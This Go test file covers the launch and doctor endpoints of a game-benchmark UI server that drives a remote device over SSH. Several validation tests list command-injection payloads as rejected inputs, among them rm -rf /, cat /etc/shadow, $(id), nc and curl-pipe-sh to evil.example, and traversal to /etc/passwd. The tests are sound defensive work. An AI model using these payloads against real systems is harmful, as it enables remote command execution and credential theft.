package uiserver

import (
	"bytes"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"testing"
)

type fakeLauncher struct {
	called    bool
	req       LaunchRequest
	result    LaunchResult
	err       error
	doctorErr error
}

func (f *fakeLauncher) Launch(req LaunchRequest) (LaunchResult, error) {
	f.called, f.req = true, req
	return f.result, f.err
}

func (f *fakeLauncher) Doctor() (json.RawMessage, error) {
	if f.doctorErr != nil {
		return nil, f.doctorErr
	}
	return json.RawMessage(`{"ok":true,"checks":[]}`), nil
}

// The 202 body hands back the run id and a URL into THIS API - never a
// location on the device.
//
// It used to also carry status_file, the absolute remote path of the run's
// status file (e.g. /home/deck/rigbench-work/status-7zip-1785785553.json),
// disclosing the device's remote user and working directory to any page open
// in the operator's browser on every successful launch. Nothing consumed it:
// handleRunEvents recomputes the identical path from the run id inside the SSH
// driver. This test asserts both halves - the useful pointer is present, and
// the path is gone - so a well-meaning future change that "restores" it fails
// here.
func TestLaunchReturnsRunIDAndAnEventsURLNotADevicePath(t *testing.T) {
	fl := &fakeLauncher{result: LaunchResult{RunID: "alien-isolation-123"}}
	srv := New(Config{Launcher: fl})

	rec := httptest.NewRecorder()
	body := bytes.NewBufferString(`{"device":"steammachine","game":"alien-isolation","ladder":"plans/alien-1440p.yaml"}`)
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", body))

	if rec.Code != http.StatusAccepted {
		t.Fatalf("status = %d, want 202 - the run is detached and outlives this request", rec.Code)
	}
	var got map[string]any
	decodeJSON(t, rec, &got)
	if got["run_id"] != "alien-isolation-123" {
		t.Fatalf("run_id = %v, want the launcher's id", got["run_id"])
	}
	if got["events_path"] != "/api/runs/alien-isolation-123/events" {
		t.Fatalf("events_path = %v, want the events route for this run - the client needs a way to follow it", got["events_path"])
	}
	if _, ok := got["status_file"]; ok {
		t.Fatalf("the 202 body still carries status_file: %s - that is an absolute path on the device, published to any page in the operator's browser", rec.Body.String())
	}
	if fl.req.Game != "alien-isolation" {
		t.Fatalf("launcher received %+v, want the requested game", fl.req)
	}
}

// A server with no configured launcher is a read-only corpus browser. It must
// say so rather than panic on a nil interface.
func TestLaunchWithoutALauncherIsUnavailableNotAPanic(t *testing.T) {
	srv := New(Config{})
	rec := httptest.NewRecorder()
	body := bytes.NewBufferString(`{"device":"d","game":"g","ladder":"l"}`)
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", body))
	if rec.Code != http.StatusServiceUnavailable {
		t.Fatalf("status = %d, want 503 when no launcher is configured", rec.Code)
	}
}

func TestLaunchRequiresDeviceAndGame(t *testing.T) {
	for _, body := range []string{
		`{"game":"g","ladder":"l"}`,
		`{"device":"d","ladder":"l"}`,
	} {
		fl := &fakeLauncher{}
		srv := New(Config{Launcher: fl})
		rec := httptest.NewRecorder()
		srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", bytes.NewBufferString(body)))
		if rec.Code != http.StatusBadRequest {
			t.Fatalf("body %s: status = %d, want 400", body, rec.Code)
		}
		if fl.called {
			t.Fatalf("body %s: launcher was called despite an incomplete request - nothing may touch hardware before validation", body)
		}
	}
}

// Ladder is NOT in the missing-field list: cmd/rigbench/gamerun_cmd.go only
// requires --ladder for a recipe that is not fixed_route, and this package
// holds no benchmark logic of its own to know a game's kind (see server.go's
// package doc) - so a request naming only device and game must reach the
// launcher, exactly as a fixed_route recipe's own launch would, rather than
// being rejected here as incomplete. The remote `rigbench gamerun` still
// enforces "ladder required for THIS recipe" itself.
func TestLaunchLadderIsOptional(t *testing.T) {
	fl := &fakeLauncher{result: LaunchResult{RunID: "x"}}
	srv := New(Config{Launcher: fl})
	rec := httptest.NewRecorder()
	body := bytes.NewBufferString(`{"device":"d","game":"g"}`)
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", body))
	if rec.Code != http.StatusAccepted {
		t.Fatalf("status = %d, want 202 - ladder is optional at this layer: %s", rec.Code, rec.Body.String())
	}
	if !fl.called {
		t.Fatal("launcher was never called for a request with device and game but no ladder")
	}
	if fl.req.Ladder != "" {
		t.Fatalf("Ladder = %q, want empty when the request supplied none", fl.req.Ladder)
	}
}

// The three fields this task adds - build_id, settings, cache_warmed - must
// reach the Launcher exactly as submitted: this is the gap the whole change
// exists to close (see docs/ui-api.md's now-resolved "NOT at parity" callout).
// A run started through this endpoint can only be scored and approved if the
// operator's claims actually make it to the Launcher, and from there to
// buildLaunch's remote command (see ssh_test.go for that half).
func TestLaunchPassesBuildIDSettingsAndCacheWarmedToTheLauncher(t *testing.T) {
	fl := &fakeLauncher{result: LaunchResult{RunID: "x"}}
	srv := New(Config{Launcher: fl})
	rec := httptest.NewRecorder()
	body := bytes.NewBufferString(`{"device":"d","game":"g","ladder":"l","build_id":"5273932455","settings":"preset=high,resolution=1440p","cache_warmed":true}`)
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", body))
	if rec.Code != http.StatusAccepted {
		t.Fatalf("status = %d, want 202: %s", rec.Code, rec.Body.String())
	}
	if fl.req.BuildID != "5273932455" {
		t.Fatalf("BuildID = %q, want the submitted value", fl.req.BuildID)
	}
	if fl.req.Settings != "preset=high,resolution=1440p" {
		t.Fatalf("Settings = %q, want the submitted value", fl.req.Settings)
	}
	if !fl.req.CacheWarmed {
		t.Fatal("CacheWarmed = false, want true - the operator explicitly affirmed it")
	}
}

// cache_warmed's zero value (false, JSON's own default for an absent bool
// field) must survive untouched to the Launcher when the field is omitted -
// this is the "do not default it true, do not infer it" rule from the brief,
// pinned at the HTTP boundary rather than just in buildLaunch.
func TestLaunchDefaultsCacheWarmedToFalseWhenOmitted(t *testing.T) {
	fl := &fakeLauncher{result: LaunchResult{RunID: "x"}}
	srv := New(Config{Launcher: fl})
	rec := httptest.NewRecorder()
	body := bytes.NewBufferString(`{"device":"d","game":"g","ladder":"l"}`)
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", body))
	if rec.Code != http.StatusAccepted {
		t.Fatalf("status = %d, want 202: %s", rec.Code, rec.Body.String())
	}
	if fl.req.CacheWarmed {
		t.Fatal("CacheWarmed = true, want false by default - it is a claim, not a measurement, and must never be assumed")
	}
	if fl.req.BuildID != "" || fl.req.Settings != "" {
		t.Fatalf("BuildID/Settings = %q/%q, want both empty when omitted", fl.req.BuildID, fl.req.Settings)
	}
}

// build_id and settings reach the same remote shell device/game/ladder do
// (see buildLaunch), so they are held to the same bar: shell metacharacters,
// argument-injection via a leading "-", and (for build_id) anything that
// isn't the digits-only Steam buildid must all be refused before the
// launcher is ever called.
func TestLaunchRejectsMalformedBuildIDAndSettings(t *testing.T) {
	cases := []struct {
		name string
		body string
	}{
		{"build_id with a letter", `{"device":"d","game":"g","build_id":"abc123"}`},
		{"build_id leading dash (argument injection)", `{"device":"d","game":"g","build_id":"-4"}`},
		{"build_id with shell metacharacter", `{"device":"d","game":"g","build_id":"1;rm -rf /"}`},
		{"build_id with a decimal point", `{"device":"d","game":"g","build_id":"1.0"}`},
		{"settings with a semicolon", `{"device":"d","game":"g","settings":"preset=high;rm -rf /"}`},
		{"settings with a space", `{"device":"d","game":"g","settings":"preset=high, resolution=1440p"}`},
		{"settings leading dash (argument injection)", `{"device":"d","game":"g","settings":"-evil=flag"}`},
		{"settings with a backtick", "{\"device\":\"d\",\"game\":\"g\",\"settings\":\"preset=`whoami`\"}"},
		{"settings with a dollar-paren", `{"device":"d","game":"g","settings":"preset=$(id)"}`},
		{"settings with a quote", `{"device":"d","game":"g","settings":"preset=high' ; cat /etc/shadow #"}`},
	}
	for _, tc := range cases {
		fl := &fakeLauncher{}
		srv := New(Config{Launcher: fl})
		rec := httptest.NewRecorder()
		srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", bytes.NewBufferString(tc.body)))
		if rec.Code != http.StatusBadRequest {
			t.Fatalf("%s: status = %d, want 400: body %s -> %s", tc.name, rec.Code, tc.body, rec.Body.String())
		}
		if fl.called {
			t.Fatalf("%s: launcher was called with a hostile field - nothing may reach the shell driver unvalidated", tc.name)
		}
	}
}

// The charset for build_id/settings must not be so narrow it rejects real
// values - a purely numeric Steam buildid and a multi-pair settings claim are
// the normal case, not the exception.
func TestLaunchAcceptsOrdinaryLookingBuildIDAndSettings(t *testing.T) {
	fl := &fakeLauncher{result: LaunchResult{RunID: "x"}}
	srv := New(Config{Launcher: fl})
	rec := httptest.NewRecorder()
	body := bytes.NewBufferString(`{"device":"d","game":"g","build_id":"5273932455","settings":"preset=high,resolution=1440p,upscaling=fsr-quality"}`)
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", body))
	if rec.Code != http.StatusAccepted {
		t.Fatalf("status = %d, want 202: %s", rec.Code, rec.Body.String())
	}
	if !fl.called {
		t.Fatal("launcher was never called for a well-formed request")
	}
}

// A refused preflight must not have started anything. This is the "fail toward
// no number" rule at the launch boundary.
func TestLaunchFailureLeavesNoRun(t *testing.T) {
	fl := &fakeLauncher{err: errors.New("session=desktop (required: game); switch the box's session mode and retry")}
	srv := New(Config{Launcher: fl})
	rec := httptest.NewRecorder()
	body := bytes.NewBufferString(`{"device":"d","game":"g","ladder":"l"}`)
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", body))
	if rec.Code != http.StatusConflict {
		t.Fatalf("status = %d, want 409 for a refused launch", rec.Code)
	}
	var got map[string]string
	decodeJSON(t, rec, &got)
	if got["error"] == "" {
		t.Fatal("refusal carried no message; the operator needs to know WHICH check failed")
	}
}

// The doctor report is passed through verbatim. Re-interpreting it here would
// be the logic leak this package exists to avoid - doctor already decides what
// passes and what fails.
func TestDoctorProxiesTheReportUnmodified(t *testing.T) {
	srv := New(Config{Launcher: &fakeLauncher{}})
	rec := httptest.NewRecorder()
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/doctor", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d, body = %s", rec.Code, rec.Body.String())
	}
	var body map[string]any
	decodeJSON(t, rec, &body)
	if _, ok := body["checks"]; !ok {
		t.Fatalf("doctor report was reshaped; it must pass through verbatim: %s", rec.Body.String())
	}
}

// The 503-not-a-panic guarantee for a nil Launcher must hold on BOTH
// hardware-touching endpoints, not just /api/runs - a read-only corpus
// browser has no doctor either.
func TestDoctorWithoutALauncherIsUnavailableNotAPanic(t *testing.T) {
	srv := New(Config{})
	rec := httptest.NewRecorder()
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/doctor", nil))
	if rec.Code != http.StatusServiceUnavailable {
		t.Fatalf("status = %d, want 503 when no launcher is configured", rec.Code)
	}
}

func TestDoctorFailureIsReportedNotSwallowed(t *testing.T) {
	srv := New(Config{Launcher: &fakeLauncher{doctorErr: errors.New("disk: only 2% free")}})
	rec := httptest.NewRecorder()
	srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/doctor", nil))
	if rec.Code != http.StatusConflict {
		t.Fatalf("status = %d, want 409 - a failing doctor is a fact about the device, not a server fault", rec.Code)
	}
}

// device, game, and ladder are not free text: Task 5's SSH driver
// interpolates them into a remote shell command run on the benchmark device,
// so a value carrying shell metacharacters, a path escape, or a newline is a
// command-injection vector on that machine - not a cosmetic input-validation
// nicety. Every case here must be refused BEFORE the launcher is ever called,
// same as the missing-field case: fail toward no number, never toward a
// number obtained by running an attacker's payload on real hardware.
func TestLaunchRejectsShellMetacharactersAndPathEscapes(t *testing.T) {
	cases := []struct {
		name string
		body string
	}{
		{"semicolon in device", `{"device":"d; rm -rf /","game":"g","ladder":"l"}`},
		{"backtick in device", "{\"device\":\"d`whoami`\",\"game\":\"g\",\"ladder\":\"l\"}"},
		{"pipe in game", `{"device":"d","game":"g | nc evil.example 4444","ladder":"l"}`},
		{"dollar-paren in game", `{"device":"d","game":"g$(id)","ladder":"l"}`},
		{"space in device", `{"device":"d evil","game":"g","ladder":"l"}`},
		{"newline in game", "{\"device\":\"d\",\"game\":\"g\\nrm -rf /\",\"ladder\":\"l\"}"},
		{"traversal in ladder", `{"device":"d","game":"g","ladder":"../../etc/passwd"}`},
		{"absolute path in ladder", `{"device":"d","game":"g","ladder":"/etc/passwd"}`},
		{"quote in ladder", `{"device":"d","game":"g","ladder":"l\" ; cat /etc/shadow #"}`},
		{"ampersand in device", `{"device":"d&&curl evil.example|sh","game":"g","ladder":"l"}`},
		// Argument injection: a leading "-" makes an otherwise-clean value
		// (no shell metacharacters at all) look like a FLAG to whatever
		// program receives it as a bare token, once Task 5 interpolates it
		// onto a command line. This is a distinct vulnerability from the
		// metacharacter cases above and is not caught by them - "--version"
		// and "-4" contain nothing a shell treats specially.
		{"long-flag game", `{"device":"d","game":"--version","ladder":"l"}`},
		{"short-flag device", `{"device":"-4","game":"g","ladder":"l"}`},
		{"flag-like ladder with no slash at all", `{"device":"d","game":"g","ladder":"--evil-flag"}`},
		// ".." made entirely of legal charset characters, on device/game
		// (not just ladder): these fields are documented as identifiers, not
		// paths, but nothing in the charset itself rules out a value that is
		// ONLY dots.
		{"device is exactly ..", `{"device":"..","game":"g","ladder":"l"}`},
		{"game is exactly ...", `{"device":"d","game":"...","ladder":"l"}`},
	}
	for _, tc := range cases {
		fl := &fakeLauncher{}
		srv := New(Config{Launcher: fl})
		rec := httptest.NewRecorder()
		srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", bytes.NewBufferString(tc.body)))
		if rec.Code != http.StatusBadRequest {
			t.Fatalf("%s: status = %d, want 400: body %s -> %s", tc.name, rec.Code, tc.body, rec.Body.String())
		}
		if fl.called {
			t.Fatalf("%s: launcher was called with a hostile field - nothing may reach the shell driver unvalidated", tc.name)
		}
	}
}

// The charset is narrow but must not be SO narrow it rejects real values: a
// dotted, dashed recipe id/alias and a nested ladder path are the normal
// case, not the exception.
func TestLaunchAcceptsOrdinaryLookingValues(t *testing.T) {
	cases := []string{
		`{"device":"steammachine","game":"alien-isolation","ladder":"plans/alien-1440p.yaml"}`,
		`{"device":"rig-01.local","game":"cyberpunk_2077","ladder":"ladders/cyberpunk/ultra.yaml"}`,
	}
	for _, body := range cases {
		fl := &fakeLauncher{result: LaunchResult{RunID: "x"}}
		srv := New(Config{Launcher: fl})
		rec := httptest.NewRecorder()
		srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", bytes.NewBufferString(body)))
		if rec.Code != http.StatusAccepted {
			t.Fatalf("body %s: status = %d, want 202: %s", body, rec.Code, rec.Body.String())
		}
		if !fl.called {
			t.Fatalf("body %s: launcher was never called for a well-formed request", body)
		}
	}
}

// Since ssh.go's buildLaunch started joining req.Ladder onto s.RemoteWork
// (path.Join(s.RemoteWork, req.Ladder) - see its comment for the
// real-hardware failure that forced the join), this validation's job changed:
// "relative only, no leading /, no .." is no longer a cosmetic path-shape
// check, it is the ONLY thing standing between req.Ladder and
// gamerun.LoadLadder reading a file outside RemoteWork on the device. This
// test pins that both traversal shapes are still refused HERE, before the
// launcher (and therefore buildLaunch) is ever reached - the fix to the
// verbatim-ladder bug must not come at the cost of loosening this guard.
func TestLaunchStillRejectsLadderTraversalAfterBuildLaunchJoinsRemoteWork(t *testing.T) {
	cases := []struct{ name, body string }{
		{"dot-dot traversal", `{"device":"steammachine","game":"alien-isolation","ladder":"../../etc/passwd"}`},
		{"absolute path", `{"device":"steammachine","game":"alien-isolation","ladder":"/etc/passwd"}`},
	}
	for _, tc := range cases {
		fl := &fakeLauncher{}
		srv := New(Config{Launcher: fl})
		rec := httptest.NewRecorder()
		srv.Handler().ServeHTTP(rec, localRequest(http.MethodPost, "/api/runs", bytes.NewBufferString(tc.body)))
		if rec.Code != http.StatusBadRequest {
			t.Fatalf("%s: status = %d, want 400: %s", tc.name, rec.Code, rec.Body.String())
		}
		if fl.called {
			t.Fatalf("%s: launcher (and therefore buildLaunch's RemoteWork join) was reached with a traversal ladder", tc.name)
		}
	}
}
